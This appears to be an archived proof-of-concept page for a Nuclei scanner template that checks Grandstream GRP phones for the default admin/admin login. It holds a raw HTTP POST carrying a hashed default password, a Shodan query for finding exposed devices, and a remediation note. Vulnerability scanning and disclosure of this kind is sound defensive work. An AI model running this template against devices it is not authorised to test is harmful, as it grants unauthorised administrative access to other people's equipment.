---
title: 'grandstream-grp-default-login: Grandstream GRP - Default Login'
cve: ''
severity: 高危
type: ''
vendor: grandstream
product: Grandstream GRP
published: '2026-06-17'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/grandstream/grandstream-grp-default-login.yaml
biupoc_url: https://poc.biu.life/ti/rnV--OKcSG_o_-x_EmkuQumWDjf1RPS_F2LLRRVuKXDWogIV_8nk2qS6ZjVUmplGPv_2oycuSNCnzTDWakl3t2JV1618QdVe
references: []
---

# grandstream-grp-default-login: Grandstream GRP - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rnV--OKcSG_o_-x_EmkuQumWDjf1RPS_F2LLRRVuKXDWogIV_8nk2qS6ZjVUmplGPv_2oycuSNCnzTDWakl3t2JV1618QdVe) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Grandstream GRP
- **收录日期**：2026-06-17
- **PoC 状态**：Public

## 描述

Grandstream GRP series devices use default credentials (admin/admin). The web UI login sends a SHA-256 hash of the password to /cgi-bin/access. Successful authentication returns a JSON response with a session token, indicating full admin access to the device management interface.

## PoC

```yaml
id: grandstream-grp-default-login

info:
  name: Grandstream GRP - Default Login
  author: DhiyaneshDK
  severity: high
  description: |
    Grandstream GRP series devices use default credentials (admin/admin). The web UI login sends a SHA-256 hash of the password to /cgi-bin/access. Successful authentication returns a JSON response with a session token, indicating full admin access to the device management interface.
  remediation: |
    Change the default administrator password immediately. Update firmware to the latest version which generates random passwords on factory reset.
  metadata:
    verified: true
    max-request: 1
    vendor: grandstream
    shodan-query: tl.account.ucm.js
  tags: default-login,grandstream,grp,iot,vuln

http:
  - raw:
      - |
        POST /cgi-bin/access HTTP/1.1
        Host: {{Hostname}}
        X-Requested-With: XMLHttpRequest
        Accept: application/json, text/plain, */*
        Content-Type: application/x-www-form-urlencoded
        Origin: {{RootURL}}
        Referer: {{RootURL}}

        access={{sha256("admin")}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"response":"success"'
          - '"body":'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402203648e803bc2f1e65b0498364439e4e51094c2a09378c3078782e56f10e2159d002202dd2cf94f3372e4067165ff062a42548b7acc7fc6c41663477b2af9a9f97de73:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_grandstream-grp-default-login-grandstream-grp-default-login.yaml`](../../pocs/2026/2026_grandstream-grp-default-login-grandstream-grp-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/grandstream/grandstream-grp-default-login.yaml
- 无
